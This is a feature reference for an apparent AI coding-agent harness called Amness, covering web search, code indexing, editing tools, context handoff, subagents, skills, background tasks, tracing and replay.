   - `tavily`, `brave` or `exa`: needs that engine's key (`/set tavilyKey`, `/set braveKey`, `/set exaKey`, or the `TAVILY_API_KEY`, `BRAVE_API_KEY`, `EXA_API_KEY` environment variables). Keys are kept in your system's key store. Brave has a free key at api-dashboard.search.brave.com.
   - `duckduckgo`: needs no key. DuckDuckGo often blocks automated searches after a few quick queries. Then the search asks Stack Overflow, Wikipedia and GitHub instead, and the first line of the result says so.
   - `open`: only Stack Overflow, Wikipedia and GitHub. These are their official public APIs, so they allow automated use and need no key. They are good for programming questions, but they are not a full web search. GitHub allows 60 searches an hour without a token.
   - If nothing answers, the tool tells the agent that search is not working and not to retry, so it does not try again and again.
4. If a keyed engine fails (for example, its quota is used up), that search falls back to DuckDuckGo (and then to Stack Overflow, Wikipedia and GitHub), and the result says so.
5. **Search without a cloud key (good with a local model).** Run [SearXNG](https://docs.searxng.org/), a free meta-search engine, on your own machine or home server. It asks several engines for you, so one engine blocking you matters less. Start it with Docker, then allow JSON results in its `settings.yml`:

   ```yaml
   search:
     formats: [html, json]
   ```

   Then `/set searxngUrl http://<host>:8080` (or the `SEARXNG_URL` environment variable). The model does not need to support anything special: Amness runs the search, and any model that can call tools can use it.
6. **The model's own search (Claude and OpenAI).** With Claude, or with an OpenAI model on the Responses API at api.openai.com, `auto` uses the provider's own search, unless you set up an engine of your own (a key or a SearXNG server). You need no search key. Amness sends the provider's search tool in place of its own `web_search`, so the agent still sees one search tool. Each search shows in the chat like any other `web_search` call, in the terminal and the desktop app, with its query and the pages it found.
   - **Cost.** The provider bills each search on top of tokens. Claude: $10 per 1,000 searches, and the results count as input tokens. OpenAI: $10 per 1,000 calls, and the search content counts as tokens at the model's price. A failed search is not billed.
   - **When it is not used.** Ollama, custom servers, OpenRouter and OpenAI's Chat Completions keep Amness's own search. If your organization has turned web search off, or the model does not support it, Amness says so once and uses its own search from then on.
   - With *Read untrusted content separately* (quarantine) on, the model's own search is not used. Its results go straight to the model, so the separate reader cannot read them first.
   - Claude uses the basic search tool (`web_search_20250305`). It works on every Claude model and platform.
7. To turn a tool off, or load it only when needed, open `/tools` and change the *Web* group. Off means off: when `web_search` is off, the provider's search is not sent either.
8. Benchmark runs: `amness run --no-web` leaves both tools out. Evaluations (`amness eval`) never offer them, so results do not depend on what a search engine returns that day. The harness card records what ran the searches as `tools.web`: the engine's name, or `provider:anthropic` or `provider:openai`.

**Safety.** Text from the web is marked as untrusted data (see [Untrusted content](#untrusted-content-taint-and-secrets)). `fetch_url` refuses local and private addresses. With the provider's search, Amness sees only the titles, addresses and cited lines (the page text comes back encrypted). The taint check uses what it can see.

**Claude: clear old tool results on the server (opt-in).** Long Claude chats keep every tool result, because Amness never edits Claude's history (that would break the prompt cache). With `/set clearToolsAt 100000`, the API clears the oldest tool results once the prompt passes 100,000 tokens. It keeps the newest 4. Your saved chat does not change. Each clearing costs one new cache write, so it clears at least a quarter of that number at a time (at most 20,000 tokens). The chat shows each clearing as a trim. This uses Anthropic's context editing (beta). It is off by default because it is not measured yet.

**Status.** Default. Covered by automated tests (engine choice, fallback, the bot-check message, the open sources, SearXNG, `/web` in the terminal and the desktop app, the provider's search on Claude and OpenAI, the `/tools` off state, context editing requests). Not measured. A new search or a new page counts as progress for the no-progress guard (at most 12 per run). Clearing old tool results on Claude is opt-in and not measured.

## Code index

**What it is.** A search index of your source code, built without any extra software. It records symbols (functions, classes, types), the import graph and where each symbol is used. It supports TypeScript and JavaScript, Python, Go, Rust, Java, Kotlin, C#, Ruby, PHP, C and C++, Swift and Scala. It updates itself using file modification times.

**Why you would use it.** In a large repository one call can answer "where does this live and who depends on it". Without the index the agent needs many `grep` calls.

**How to use it.** Nothing to set up. When the repository has 25 or more source files, Amness gives the agent three read-only tools:

| Tool | What it returns |
|---|---|
| `repo_map(query)` | the most relevant files for a few words, with their main symbols and how many files import each |
| `find_refs(symbol)` | where the symbol is defined and which files use it |
| `impact(path)` | which files import this file, directly and one step further, and which of its symbols are used elsewhere |

**Example.** The agent calls `find_refs` with `parseConfig`. The result looks like this:

```text
definitions:
  src/config.ts:12  export function parseConfig(text: string): Config
used in 3 file(s):
  src/cli.ts  (4×)
  src/server.ts  (2×)
  test/config.test.ts  (1×)
```

**Limits and common problems.**

- Small repositories do not get the tools, because tool descriptions cost tokens.
- The index is approximate. It finds symbols with regular expressions and resolves imports by convention. It points the way, and the agent still reads the code.
- In the library, `index: false` turns it off, and `index: { minFiles: n }` changes the threshold.
- Status: default. Covered by automated tests. The eval suite has a task for a mid-sized repository, and `full-index` switches the index off. No result is published yet, so whether it pays off for your model is not measured.

**Related pages.** [Agent loop](agent-loop.md), [Evaluating the harness](evaluation.md).

## Editing

**What it is.** Three tools change files: `edit_file`, `write_file` and `apply_patch`. The agent must read an existing file before it changes it. The same permission rules apply to all three.

**Why you would use it.** Each tool fits a different job. A small change, a new file and a change across many files each have a tool.

**How to use it.** You do not call these tools. The agent does. Knowing the rules helps you read what it does:

- `edit_file` replaces exact text that is unique in the file. It also accepts an `edits` list of several replacements. They are applied in order, and either all of them work or none of them. If the text differs only in indentation, it is still matched when it is unique, and the result says so.
- `write_file` creates a file or replaces one that the agent has read.
- `apply_patch` changes several files at once. It takes the format of Codex, or an ordinary unified diff:

  ```text
  *** Begin Patch
  *** Update File: src/app.ts
  @@ function start
  -  const port = 3000;
  +  const port = Number(process.env.PORT ?? 3000);
  *** End Patch
  ```

  The format also supports `*** Add File: path`, `*** Delete File: path` and `*** Move to: path`. A line such as `@@ function name` narrows the place where a hunk is searched.

**Example.** A patch has two files, and the second hunk does not match. The result is:

```text
ERROR: nothing was changed.
- <the reason for each failed hunk>
Re-read the files if they may differ from what you assumed.
```

**Limits and common problems.**

- `apply_patch` is all or nothing. If any hunk of any file fails, nothing is written, and every failure is named.
- A patch is judged file by file by the permission rules. One denied file denies the patch.
- Writing to `.git/` or to the rule and hook files is refused by the safety floor.
- Status: default. Covered by automated tests.

**Related pages.** [Permission rules and the safety floor](#permission-rules-and-the-safety-floor), [Agent loop](agent-loop.md).

## Send each file line once

**What it is.** A model often reads a file in pieces: lines 1 to 120, then 90 to 220, then the whole file. When it reads lines it already has, Amness sends one short line in their place, for example `(lines 10-30 unchanged: already above in the output of call k3)`. Only the new lines are sent again.

**Why you would use it.** It is on by default. File reads are most of what a coding agent reads. In 632 recorded reads from real sessions, about 30% of the read text was lines the model had already received, in a file that had not changed.

**How it works.**

1. Amness remembers which line numbers each read delivered, for each file.
2. A later read of the same file, while the file has not changed, replaces each run of 6 or more lines that are still in the conversation with one marker line.
3. If that earlier output is shortened later (to keep the context small), the marker is changed to say so: `read them again if you need them`.

**Example.** The model reads `src/app.ts` lines 1 to 30, then lines 10 to 45. The second result is:

```text
(lines 10-30 unchanged: already above in the output of call k1)
31	export function main() {
…
```

**Limits and common problems.**

- A file that changed since the first read (different size or time) is always sent in full.
- Only `read_file` uses it. A tool of your own can use it with `overlap: true`, but only together with `stamp`.
- To switch it off: `off: ["readdelta"]` in the library, or the ablation variant `full-readdelta` in `amness eval`.
- Status: covered by automated tests. The 30% figure is from recorded sessions. Not measured yet: whether models solve tasks as well, or read more often, with the markers.

**Related pages.** [Replay](#replay-test-harness-changes-offline), [Budgets](budgets.md).

## Rewrite old messages only when it pays (library, opt-in)

**What it is.** To keep a long run small, Amness shortens old tool output. But any change to an old message also stops the provider's prompt cache from matching from that point on. Then everything after it is read again at the full price. With `governRewrites: true`, Amness only shortens old messages when the tokens saved in later requests are worth more than the cache lost.

**Why you would use it.** To try it on your own sessions. It is off by default because it did not help clearly in our measurement.

**How to use it.**

1. Pass the option to the library:

   ```ts
   const agent = createCodeAgent({ model, cwd, governRewrites: true, cachedPrice: 0.1 });
   ```

2. `cachedPrice` is the price of cached input as a share of fresh input (default `0.1`). `cacheTtlMs` is how long the provider keeps the cache (default 5 minutes). After a longer pause, the cache is gone anyway, so a rewrite costs nothing extra.

**Limits and common problems.**

- Measured with `amness replay` on 21 recorded sessions: compared with the fixed rule, the total cost changed between -0.7% and +5.6%, with no clear direction. On one long session, never shortening old messages cost 20% more. So shortening does pay on average.
- When the context window is almost full, Amness shortens anyway.
- Not available as a chat setting.

**Related pages.** [Replay](#replay-test-harness-changes-offline), [Library](library.md).

## Early handoff (opt-in)

**What it is.** When a long run fills the context window, Amness works in two steps. At 80% full it shortens old tool output. At 90% full it asks the model for a handoff note and continues from that note in a fresh context. Writing the note is an extra model call, and the run waits for it. With early handoff, Amness starts writing the note in the background at 70% full, and the run goes on. At 90% the note is usually ready, so there is no wait.

The idea comes from recent work on starting compaction before the context is full (Microsoft's CompactionBench preprint, and arXiv 2605.23296).

**How the new context is built.** The note covers the history up to the moment it was started. Every message after that moment is kept word for word after the note, so nothing new is lost. A tool result always stays with the call that made it.

**When it falls back to the normal handoff.**

- The background call failed: Amness writes the note the normal way and waits for it.
- The note is not ready at 90%: Amness waits for it.
- The messages since the note started are too big to keep (the new context would be over 70% full): Amness writes a new note the normal way.
- Shortening old output brought the context back under 70%: the note is not needed. Amness drops it and starts a new one the next time the context passes 70%.

**How to use it.**

- Terminal and desktop: `/harness early on` (or the Harness list in `/harness`, or Settings).
- `amness run --early-handoff`.
- Library: `createCodeAgent({ model, cwd, earlyHandoff: true })`, or `createHarness({ ..., earlyHandoff: true })`.

**Limits and common problems.**

- It only works when the context window is known (`contextWindow`, or a model with a known window). The fixed `rollover` setting without a window does not use it.
- The background note is a real model call. It counts against your budget like a normal handoff. A note that is dropped still costs what it used.
- When the note was written early, the `rollover` event says "prepared early".
- Status: opt-in. Covered by automated tests. Not measured.

**Related pages.** [Budgets](budgets.md), [Library](library.md).

## One more chance at the step limit (opt-in)

**What it is.** Every run has a step limit: the most model turns it may take (60 in the chat, 40 for a task). When a run reaches it, it stops, even when it was about to finish. With the step extension on, a run that reaches its limit gets one extension, but only when it is still making progress. The extra steps are half the limit by default (60 becomes 90), or a number you choose. There is never a second extension.

**The rule.** "Progress" is what the no-progress guard measures, never what the model says: a first or a new change to a file, fewer failing tests or build errors, a check that passes after a change, a file read for the first time, a new web search or page, new output from a running program, the first start of a background program, or a failing command that now succeeds. When at least one of the last 3 turns before the limit made progress, the run gets the extension. When none did, it stops at the old limit, as it does today.

**What you see.** A line "step limit raised once: 60 → 90" in the terminal and in the desktop, and the LOOP panel shows the new limit. The model gets one short message that says how many steps it has now. The "3 steps left" reminder moves to 3 steps before the new limit.

**Why you would use it.** A study of turn limits for coding agents (arXiv 2510.16786, "More with Less") found that a lower limit plus one extension kept the solve rate of a fixed limit and cost 12–24% less. We have only read a summary of it. This lets you try the idea: a lower step limit with the extension on.

**How to use it.**

1. In the chat (terminal or desktop): `/harness extend on` (half the limit), `/harness extend 20` (20 more steps) or `/harness extend off`. It is also in `/harness` and in the desktop's Harness settings as **Step extension**.
2. One run: `amness run --extend "task"`, or `--extend-by 20`.
3. Library: `createCodeAgent({ model, cwd, maxSteps: 30, extend: true })` (or `extend: 15`).
4. To compare: `amness eval --variants steps:30,steps:20+10`. `steps:20+10` starts at 20 steps and adds 10 once while there is progress; `steps:30` is a fixed limit of 30. `steps:extend` adds half the usual limit.

**Limits and common problems.**

- A run that reads many new files near the end counts as making progress, even when it does not get closer to the answer. Reads count at most 15 times per run.
- The extension is checked only at the limit. A run stopped by the budget, the no-progress guard or you is not extended.
- Status: Opt-in. Not measured. Covered by automated tests with scripted models.

**Related pages.** [Agent loop](agent-loop.md), [Evaluating the harness](evaluation.md).

## Agentic work style: hand off a task (opt-in)

**What it is.** One switch for a task you hand off and check later. The default style is **interactive**: Amness works as it does today. The **agentic** style turns on settings that already exist, all at once. It adds no new loop behaviour.

**What agentic turns on.**

- The model does not stop to ask you to choose. It picks the most reasonable option, goes on, and writes its assumption down. It still asks when it truly cannot go on (a missing key, or a destructive step nobody asked for). This is a note in the prompt; no tool is taken away.
- The step extension (`/harness extend on`) and early handoff (`/harness early on`).
- The finish checks stay on, even when your profile or `/harness` switched off `coverage` or `audit`.
- Your token cap (`maxTokens`, `--max-tokens`) still applies.
- A final report. When the model finishes after changing files, its summary must end with four parts: Changed, Checked, Assumptions, Left. If a part is missing, the finish is sent back once.

**What it does not change.** The permission mode. Safety stays your choice. With agentic and the default mode (Ask), Amness still asks before edits and commands. Use Auto-edit or Yolo if you want it to run without you.

**How to use it.**

1. In the chat (terminal or desktop): `/style agentic`, and `/style interactive` to go back. It is also in Settings (Chat → **Work style**). The terminal shows `⇢ agentic` in the footer or the header. The desktop shows an **Agentic** button beside the permission mode; click it to switch. A change during a run counts from your next message.
2. One run: `amness run --style agentic "task"`. The first `--json` line and the harness card record the style.
3. To measure it, run the same tasks with `--style agentic` and without it in the Evaluation Studio.

**Limits and common problems.**

- The report check runs only when the model calls `finish`. A plain chat answer is not checked.
- The check looks for the four words, not for good content.
- Status: Opt-in. Not measured. Covered by automated tests with scripted models.

**Related pages.** [One more chance at the step limit](#one-more-chance-at-the-step-limit-opt-in), [Early handoff](#early-handoff-opt-in), [Evaluating the harness](evaluation.md).

## Language-server diagnostics (opt-in)

**What it is.** A *language server* is a program that knows a programming language and reports its errors. With this feature, the result of each edit also lists the errors that the language server reports for the file that was just changed.

**Why you would use it.** The agent sees a type error one step after it makes it. It does not wait until the end of the task.

**How to use it.**

1. Install a language server. Amness finds these on your `PATH`: `typescript-language-server` (TypeScript and JavaScript), `pyright-langserver` (Python), `gopls` (Go) and `rust-analyzer` (Rust).
2. Turn the feature on:

   ```text
   /lsp on
   ```

   Or set `"lsp": true` in `~/.amness/config.json`. In the library, use `lsp: true`.

**Example.** An edit result then ends with a block like this:

```text
[language server: 1 error(s) in the file you just changed; fix them before moving on]
src/total.ts:8:10  Type 'string' is not assignable to type 'number'. (ts)
```

**Limits and common problems.**

- Only errors are shown, up to 6 for each file, for up to 4 files per edit. Nothing is added when the file is clean or when no server is installed.
- A server starts the first time it is needed and stops when the session ends. Amness waits up to 5 seconds for an answer.
- `amness run` has no `--lsp` flag.
- If you have no language server, `/check <command>` runs a fast command, such as `npx tsc --noEmit`, after every edit and returns failures to the model. `amness run --check <command>` does the same.
- Status: opt-in. Covered by automated tests with a scripted server. Not measured on a real model.

**Related pages.** [Agent loop](agent-loop.md).

## Background processes

**What it is.** Four tools for commands that do not end by themselves, such as a dev server or a test watcher. The `sh` tool waits for a command to finish, so it cannot do this.

**Why you would use it.** The agent can start a server, read its logs while it works, and stop it.

**How to use it.** The agent uses the tools. You can look at the processes and stop them:

1. See the running processes. The sidebar shows them too:

   ```text
   /procs
   ```

2. Stop one:

   ```text
   /procs stop p1
   ```

The tools are `sh_start` (starts a command and returns an id such as `p1`), `sh_read` (new output since the last read, with an optional wait of up to 10 seconds), `sh_stop` and `sh_list`.

**Example.**

```text
Background processes
  p1   npm run dev                  running · pid 48213 · 95s
```

**Limits and common problems.**

- `sh_start` follows the same permission rules as `sh`, and the sandbox applies to it.
- Amness keeps the last 200 KB of output for each process. At most 5 processes run at once.
- `sh_stop` sends `SIGTERM` to the whole process group, then `SIGKILL` after 2 seconds. All processes are killed when you exit.
- Plan mode hides `sh_start`.
- Status: default. Covered by automated tests.

**Related pages.** [Using the chat](usage.md).

## Image input

**What it is.** You can show the model a picture, such as a screenshot of a bug.

**Why you would use it.** A picture often explains a layout problem faster than words.

**How to use it.**

1. In the chat, mention the file with `@`. The file must be inside the project:

   ```text
   Why does the button in @screenshot.png look broken?
   ```

2. In a headless run, use `--image`. Repeat the flag for more pictures:

   ```bash
   amness run --image shot.png "fix the layout bug shown in the picture"
   ```

Allowed types are png, jpg, gif and webp. The limits are 5 MB for each picture and 4 pictures in one message.

**Example.** After you send a message with `@screenshot.png`, the chat shows `attached screenshot.png (image)`.

**Limits and common problems.**

- OpenAI (Responses and Chat) and Claude get the picture as it is. For local servers, Amness guesses from the model name whether the model can see pictures (for example `llava`, `gemma3`, a name with `-vl`, `pixtral`). If the model does not look like a vision model, the chat shows a message and does not send the picture. `amness run` stops with exit code 2.
- A picture stays in the conversation. It is sent again, and billed again, with every later request. Start a new conversation when you are done with it.
- You cannot paste an image from the clipboard.
- Status: Covered by automated tests at the level of the data sent to the provider. Not tried against live vision models.

**Related pages.** [Using the chat](usage.md), [Providers](providers.md).

## Custom subagents

**What it is.** A *subagent* is a second agent with its own fresh context. The main agent gives it a short brief, and it returns only a summary. Amness has one built-in subagent, `explore`, which is read-only. You can define more.

**Why you would use it.** A subagent can read many files without filling the main conversation. A custom one can have its own role, such as a test writer.

**How to use it.**

1. Create `.amness/agents/<name>.md`. (`.claude/agents/` also works, in the project and in your home folder.) Use this format:

   ```markdown
   ---
   name: test-writer
   description: writes unit tests for a given file
   tools: read_file, grep, list_files, write_file, edit_file, sh
   isolation: worktree
   max-steps: 20
   ---
   You write focused unit tests for the file named in the brief.
   Run the tests. Finish with a short summary and the file paths you changed.
   ```

   The front matter keys are `name`, `description`, `tools`, `model`, `isolation` and `max-steps`. The allowed tools are `list_files read_file grep write_file edit_file apply_patch sh skill`. The default is the read-only tools.
2. List the agents:

   ```text
   /agents
   ```

3. Ask the main agent to use it, or let it choose. It calls the `task` tool with a brief and an agent name.

**Example.** With `isolation: worktree`, the subagent edits a throwaway copy of `HEAD`. The main agent gets a result such as:

```text
test-writer worked in an isolated copy; nothing in your working tree has changed yet. Its changes (1 file(s): test/total.test.ts) are saved as a patch: read .amness/agents/out/test-writer-m3k2x-1.patch, then apply it with apply_patch({ file: ".amness/agents/out/test-writer-m3k2x-1.patch" }).
```

**Limits and common problems.**

- Read-only agents can run in parallel. At most 3 run at once, and at most 6 can start for one request.
- An agent with write tools shares your permission rules, the safety floor, the sandbox and the approvals. It runs alone. In plan mode it is forced to be read-only.
- Worktree isolation needs a git repository with a commit. The copy starts from the last commit, so uncommitted work is not included.
- `max-steps` is kept between 3 and 60. The default is 20.
- The `model:` key takes a job name or a model reference (see [Models per job and a fallback](#models-per-job-and-a-fallback)).
- Subagents are available in the chat. `amness run` offers the `task` tool only with `--subagents`, or when a model for `explore` is set.
- A file without a `description:` line is skipped, and `/agents` shows a warning.
- Status: default. Covered by automated tests.

**Related pages.** [Budgets](budgets.md), [Library](library.md).

## Skills

**What it is.** A skill is a folder with a `SKILL.md` file. It holds instructions for one kind of job, and it can hold helper files.

**Why you would use it.** Only the name and a one-line description go into the first message. Fifty skills cost a few hundred tokens. The model loads the full text of a skill only when the task needs it.

**How to use it.**

1. Create `.amness/skills/release/SKILL.md`:

   ```markdown
   ---
   name: release
   description: steps to cut a release of this package
   ---
   1. Run npm test.
   2. Update CHANGELOG.md.
   3. Run npm version patch.
   ```

2. List what was found:

   ```text
   /skills
   ```

Amness looks in `.amness/skills/`, `.agents/skills/` (used by Codex, Gemini CLI and OpenCode) and `.claude/skills/` (Claude Code), in the project and in your home folder. The model loads a skill with the `skill` tool. It can also read files in the skill's folder, and nothing outside it.

**Example.** `/skills` shows:

```text
Skills
  release   [project · .amness/skills]  steps to cut a release of this package
```

### See, add, switch off and remove skills

**What it is.** `/skills` in the chat, and `amness skills` on the command line, manage skills while you work. Nothing needs a restart: Amness rescans the folders each time.

| Command | What it does |
|---|---|
| `/skills` | Lists every skill. `●` means the model loaded it in this conversation (with a count), `○` means available, `⊘` means switched off. It also shows how often each skill was used in this project and whether those runs finished. |
| `/skills show <name>` | Prints the skill's instructions. Read a skill before you rely on it. |
| `/skills new <name> [description]` | Creates `.amness/skills/<name>/SKILL.md` from a template. The `description` line decides when the model loads the skill, so write it as "use when…". |
| `/skills add <folder or git URL> [user]` | Installs skills from a folder, or from a git repository (`https://github.com/owner/repo/tree/branch/path` picks a subfolder). It shows what it found, which files are scripts, and any problems, then asks. `user` installs for all your projects. |
| `/skills remove <name>` | Moves the folder to `.amness/skills-trash`, so you can get it back. |
| `/skills off <name>`, `/skills on <name>` | Switches a skill off or on for this project. A skill that is off is not listed to the model and cannot be loaded. |
| `/skills draft` | After you finished something, asks the model to write a skill from the conversation. The result is only a **draft** in `.amness/skills-proposed`. |
| `/skills approve <name>`, `/skills reject <name>` | Makes a draft active, or deletes it. |

The sidebar has a **SKILLS** panel with the same marks, so you can see at a glance which skill the model is using. A loaded skill also appears as a line in the transcript.

**Which skills the model sees.** With 8 skills or fewer, all are listed. With more, Amness lists the 8 that match your message best (4 in a small context window) and says how many more exist. The model can still load any of them by name. Listing, loading and finished runs are counted per skill in `.amness/skills-state.json`.

**Why drafts wait for you.** Research on skills learned from an agent's own runs found that it is not an automatic gain: it helped some models a little and made others much worse ([EvoClawBench, arXiv 2607.09711](https://arxiv.org/abs/2607.09711)). Task-specific skills worked better than personal-preference ones ([arXiv 2608.10319](https://arxiv.org/abs/2608.10319)). So a person decides what becomes active.

**Safety.** A skill is a set of instructions that the model follows. Installing one from the internet is like running advice from a stranger. Amness never installs without asking, never follows symbolic links, refuses very large skills (200 files or 2 MB), and lists bundled scripts before you say yes. Scripts still need your approval when the model runs them.

**Limits and common problems.**

- If two skills have the same name, the project wins over your home folder, and the first folder in the list above wins over the later ones.
- A skill needs a `description:` line and a usable name. Otherwise it is skipped, and `/skills` shows a warning.
- Skill text is capped at 20,000 characters.
- Skills from a repository you cloned are untrusted instructions. They are guidance only, and they cannot grant permissions.
- Status: default. Covered by automated tests. Whether skills improve results on a real model is **not measured yet**.

**Related pages.** [Plugins](plugins.md).

## Your own commands

**What it is.** A markdown file becomes a slash command.

**Why you would use it.** You can save a prompt that you use often and share it with your team.

**How to use it.**

1. Create `.amness/commands/audit.md` in your project. Use `~/.amness/commands/` for commands that are only yours:

   ```markdown
   ---
   description: audit a folder for unused code
   ---
   Look for unused exports in $ARGUMENTS and list them. Do not change files.
   ```

2. Run it in the chat:

   ```text
   /audit src/utils
   ```

Amness replaces `$ARGUMENTS` with the text after the command name. If the file has no `$ARGUMENTS`, the text is added after the prompt. Without a `description:` line, the first line of the file is used.

**Example.** `/audit src/utils` sends this to the agent: `Look for unused exports in src/utils and list them. Do not change files.`

**Limits and common problems.**

- A project command wins over a user command with the same name.
- Commit the folder `.amness/commands` to share the commands.
- Amness checks the folder again about every 2 seconds, so a new file appears without a restart.
- Status: default. Covered by automated tests of the loader. Not verified: what happens when a custom command has the same name as a built-in command.

**Related pages.** [Using the chat](usage.md).

## Work on several things at once: background tasks and live chats

**What it is.** You can give Amness a task to do in the background and keep working, in the terminal, in the desktop app and from scripts. Each background task, and each extra chat that works at the same time on the same project, gets its own git worktree: a separate copy of the project on its own branch. So two jobs never edit the same files. Each chat can use its own provider and model.

**Why you would use it.** A long job (a refactor, a test run that takes minutes, a slow local model) does not block you. You can ask a quick question with Claude while a local model works on something else.

**How to use it.**

1. In the chat (terminal or desktop), start a background task:

   ```text
   /bg add a --json flag to the export command and test it
   ```

   Amness answers `started background task 1 in amness/bg-1-…` and you can keep typing. The sidebar shows it under **TASKS**.
2. When it ends, you get a notice in the chat and a system notification: what it said, and how many files it changed.
3. Look at it, then take its changes or throw them away:

   ```text
   /bg show 1
   /bg apply 1
   /bg drop 1
   ```

   `/bg` alone lists the tasks, and `/bg stop 1` stops one.
4. In the desktop app, you can also just open another chat while one works: click **New chat** or another conversation. The working chat keeps going. Its line in the chat list pulses, and it is marked when it waits for you (an approval or a question). A toast tells you when it finishes. Click it to go back. Each chat keeps its own provider and model, so `/provider` in one chat does not change the others.
5. From a script, start a run that keeps going after the command returns:

   ```bash
   amness run --background --server lab "update the changelog for the last 10 commits"
   amness tasks                 # list them
   amness tasks <id>            # the result
   amness tasks --apply <id>    # take its changes
   ```

**Example.** `/bg` shows:

```text
Background tasks
  ● 1. add a --json flag to the export command and test it  · running (sh) · 12 steps · 95s
  ✓ 2. fix the typo in the README  · done · 3 steps · 20s · 1 file(s) changed
```

**Limits and common problems.**

- Background tasks and extra chats on the same project need a git repository with a commit (for the worktree). Outside git, `/bg` refuses; an extra desktop chat then shares the folder, and Amness says so. `"desktop": { "parallelWorktree": false }` in the config makes extra chats share the folder on purpose.
- A worktree starts from the last commit, so work you have not committed is not in it.
- Nobody is there to approve, so a background task may edit files in its own worktree, but a command that needs approval is refused (the agent is told so). In `yolo` mode it may run them, as you do.
- `/bg apply` puts the changes into your working tree as uncommitted changes. `/undo` does not cover them; review them with git. If they do not apply cleanly, they stay on the task's branch.
- At most 3 background tasks run at once. They stop when you close Amness; their worktrees stay, so you can still look at the branches.
- A local server with one slot answers one request at a time, so parallel jobs on it wait for each other.
- Two windows can now save settings at the same time: each writes only what it changed.
- Status: covered by automated tests (background tasks in a real git repository, two live desktop chats, a real `amness run --background`). Not used on real work yet.

## Several agents at once: best-of-n and parallel parts

**What it is.** Two ways to use several agents on a task. Each agent works in its own git worktree, so attempts cannot disturb each other or your files. Your `--verify` command decides what is kept.

**Why you would use it.** *Best-of-n* gives the agent more than one try when the first try fails. *Parallel parts* runs independent parts of a job at the same time.

**How to use it.**

1. Best-of-n. The command tries the task up to 3 times, one after the other. It stops at the first attempt that passes. It applies the winner to your files:

   ```bash
   amness run --best-of 3 --verify "npm test" "fix the date parsing bug"
   ```

2. Parallel parts. Write a file with the parts:

   ```json
   [
     { "name": "docs", "task": "update the README for the new flag" },
     { "name": "tests", "task": "add tests for the new flag" }
   ]
   ```

   Then run it:

   ```bash
   amness run --parts parts.json --verify "npm test"
   ```

   Each part must pass `--verify` in its own worktree. Then Amness merges the parts one at a time, in the order of the file, and runs `--verify` again after each merge.

**Example.** For best-of-n you see the attempts on stderr and the result on stdout:

```text
attempt 1: failed verify (41200 tokens)
attempt 2: passed verify (38800 tokens)
attempt 2 won and was applied
Fixed the parser to accept two-digit years.
```

For parallel parts you see one line for each part, for example `merged         docs` and `broke-verify   tests`. The possible states are `merged`, `failed-verify`, `conflict`, `broke-verify`, `no-change`, `error` and `skipped-budget`. The exit code is 0 only if every part is merged.

**Limits and common problems.**

- Both options need `--verify` and a git repository with at least one commit.
- The worktrees start from the last commit. Uncommitted work is not included.
- The token cap (`--max-tokens`) is split between the attempts or the parts. No new attempt starts after the cap is reached.
- A part that conflicts, or that breaks `--verify` after the merge, is reverted and reported. It is never left half-applied.
- The library function `bestOfN` can also run all attempts at once, break ties with extra checks and a judge function, and prefer the smaller diff. The command line does not expose these.
- More agents can cost more without solving more tasks. Compare the cost for each solved task before you rely on either option.
- Status: opt-in. Covered by automated tests with scripted agents in real git repositories. **Not measured on a real model.**

**Related pages.** [Headless and CI](headless.md), [Budgets](budgets.md).

## Tracing

**What it is.** A log of every loop event. It includes the turns (with token and cache counts), tool calls with timings, hooks, cache breaks and trims.

**Why you would use it.** When a session went wrong, you can read what happened with `grep` and `jq`.

**How to use it.**

1. In the chat, the trace is written for you to `.amness/traces/<session>.jsonl`. One line is one JSON event.
2. In a headless run, give a file name:

   ```bash
   amness run --trace run.jsonl --verify "npm test" "fix the failing test"
   ```

3. To export OpenTelemetry spans, set the address of a collector that accepts OTLP over HTTP:

   ```bash
   AMNESS_OTLP=http://localhost:4318 amness
   ```

   The spans use the GenAI attribute names, for example `gen_ai.usage.input_tokens`, `gen_ai.usage.cache_read.input_tokens` and `gen_ai.tool.name`.
4. In the chat, `/loop` (or `/trace`) shows the steps and the guards that fired. It also shows how many tokens were read again at full price after cache breaks, with an estimated cost.
5. To step through a trace frame by frame, with each exact request, the thinking, diffs and hook runs, open `/advanced`. See [Advanced](advanced.md). It also explains *full recording* and the size limit for traces (200 MB per project by default).

**Example.** List the tool calls of a session:

```bash
jq -r 'select(.kind=="toolstart") | .name' .amness/traces/<session>.jsonl | sort | uniq -c
```

**Limits and common problems.**

- Secrets are masked before they are written to the trace.
- A full disk or an unreachable collector never stops the agent.
- Full messages are recorded only in chat sessions and in runs with `--trace`. Replay needs them.
- Status: default in the chat. Covered by automated tests.

**Related pages.** [Advanced](advanced.md), [Agent loop](agent-loop.md), [Headless and CI](headless.md).

## Replay (test harness changes offline)

**What it is.** Replay feeds a recorded session back through the current harness. It calls no model and runs no real tool. The recorded model messages and tool results are used instead.

**Why you would use it.** It is a free regression test. Before you change a guard, you can see which behavior would differ on your real sessions.

**How to use it.**

1. Pick a trace that has recorded messages:

   ```bash
   amness replay .amness/traces/<session>.jsonl
   ```

2. Try a change to the settings. The options are `--off` (a comma list of guards), `--stagnation-turns`, `--max-steps` and `--context-budget` (in characters):

   ```bash
   amness replay .amness/traces/<session>.jsonl --off loop,stagnation --stagnation-turns 4
   ```

The exit code is 0 when the behavior is the same and 1 when anything differs. It is 2 for a usage error.

**Example.**

```text
run 1: 14 model turn(s), 2 difference(s)
  - recorded only: loop · same call repeated
  + replay only:   nudge · try a different approach
  (after the first difference the recording no longer matches what the model would have said, so later lines are indicative)
```

With no change to the harness, you see `identical harness behaviour`.

Each run also shows what its requests would cost to read. The part each request shares with the request before it counts as cached:

```text
  input: 22 request(s), 293594 tokens, 79% shared with the request before (cache), cost 85166 fresh-token units if cached input costs 10%, 177801 if 50%
```

Use it to compare a change (for example `--off compact`) with the current behaviour. The figures are estimates from message sizes, not a bill.

**Limits and common problems.**

- After the first difference, the model would have said something else. Treat later lines as hints.
- Traces from before replay support, or with recording off, have no model messages. Amness tells you so.
- In the library, use `replayFile`, `replayRun` and `readTrace`.
- Status: covered by automated tests. An unchanged harness reproduces a recording in the test.

**Related pages.** [Tracing](#tracing), [Evaluating the harness](evaluation.md).

## Failure mining

**What it is.** A report of the problems that repeat in your session traces. It groups finishes that your verify command rejected, loop and stagnation stops, malformed calls, denied actions, hook interventions, budget stops and tool errors. Numbers, ids and paths are normalized, so "5 failing in /a/b.test.ts" and "3 failing in /c/d.test.ts" count as one problem.

**Why you would use it.** You see which failures cost you the most, and you can turn one into an eval task so it cannot come back unnoticed.

**How to use it.**

1. Show the report in the chat, or from the shell:

   ```text
   /report
   ```

   ```bash
   amness traces
   ```

